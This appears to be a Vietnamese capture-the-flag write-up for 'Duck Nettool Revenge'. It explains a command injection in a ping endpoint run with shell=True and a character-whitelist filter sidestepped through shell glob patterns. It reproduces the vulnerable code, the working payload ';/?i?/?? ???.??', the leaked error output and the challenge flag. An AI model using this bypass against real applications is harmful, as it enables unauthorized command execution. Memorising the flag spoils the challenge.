# Duck Nettool Revenge


## Tóm tắt exploit chain

~~~text
target được ghép vào shell=True
  -> dấu ; vẫn được phép
  -> ? glob viết được /bin/sh và app.py
  -> dash parse Python source như shell script
  -> stderr được gộp vào HTTP response
  -> docstring của app.py làm lộ flag
~~~

## 1. Sink và ràng buộc input

Ứng dụng dùng input <code>target</code> trong command ping:

~~~python
ALLOWED_TARGET_RE = re.compile(r"^(?!.* \.)(?!.*\. )[i0-9.;?/ ]+$")
command = f"ping -c 1 {target}"
output = subprocess.check_output(
    command,
    shell=True,
    stderr=STDOUT,
    timeout=5,
    text=True,
    env={"PATH": "/bin:/usr/bin"},
)
~~~

<code>shell=True</code> đã tạo command injection. Regex chỉ hạn chế cách viết command. Các ký tự còn dùng được là <code>i</code>, số, <code>.</code>, <code>;</code>, <code>?</code>, <code>/</code> và space.

Hai lookahead chặn <code>" ."</code> và <code>". "</code>, nên không thể source file theo cú pháp <code>. app.py</code>. Tuy vậy <code>;</code> vẫn tách command và <code>?</code> vẫn là wildcard một ký tự của shell.

## 2. Chọn file cần leak

Đọc deployment trước khi payload giúp tránh đích sai:

| File | Trạng thái |
| --- | --- |
| <code>flag.txt</code> | root-owned, mode <code>0000</code>, không đọc được bởi app user |
| <code>flag.py</code> | decoy chứa placeholder |
| <code>app.py</code> | app user đọc được; module docstring chứa câu có flag |

Hạ tầng remote thay placeholder trong docstring bằng flag thật. Vì vậy mục tiêu là buộc process in source <code>app.py</code>, không phải đọc <code>flag.txt</code>.

## 3. Dùng glob để gọi binary và filename

Trong filesystem challenge:

~~~text
/?i?/??   -> /bin/sh
???.??    -> app.py
~~~

Pattern đầu cố định chữ <code>i</code> ở giữa <code>bin</code>, tránh glob mơ hồ như <code>/???/??</code>. Pattern thứ hai khớp duy nhất <code>app.py</code> tại working directory <code>/app</code>.

## 4. Dùng dash như một error oracle

Khi <code>/bin/sh</code> (dash) nhận <code>app.py</code> làm script, nó cố parse Python như shell. Triple-quoted Python docstring không hợp lệ trong dash; dash đưa nội dung token lỗi vào stderr.

Ứng dụng gộp <code>stderr=STDOUT</code>, do đó thông báo lỗi trở thành response HTML:

~~~text
app.py: 12:
TODO / Deployment fixes
...
- The SHA-256 hash of v1t{...} is not realistically brute-forceable
...
: not found
~~~

Không cần <code>cat</code>, redirect hoặc pipe, tất cả đều không thể viết bằng alphabet còn lại.

## 5. Payload cuối

~~~text
;/?i?/?? ???.??
~~~

Shell mở rộng và thực thi:

~~~text
ping -c 1 ; /bin/sh app.py
~~~

Payload chỉ dùng các ký tự được regex cho phép, đồng thời không chứa hai chuỗi bị lookahead chặn.

## Dấu vết kiểm chứng

Local container chỉ hiển thị <code>v1t{fake_flag}</code>, xác nhận chính xác primitive đọc docstring. Trên remote, cùng payload trả flag đã được thay vào hạ tầng:

~~~text
target=;/?i?/?? ???.??
response -> ... v1t{br0_th15_15_duck} ...
~~~

## Flag

~~~text
v1t{br0_th15_15_duck}
~~~
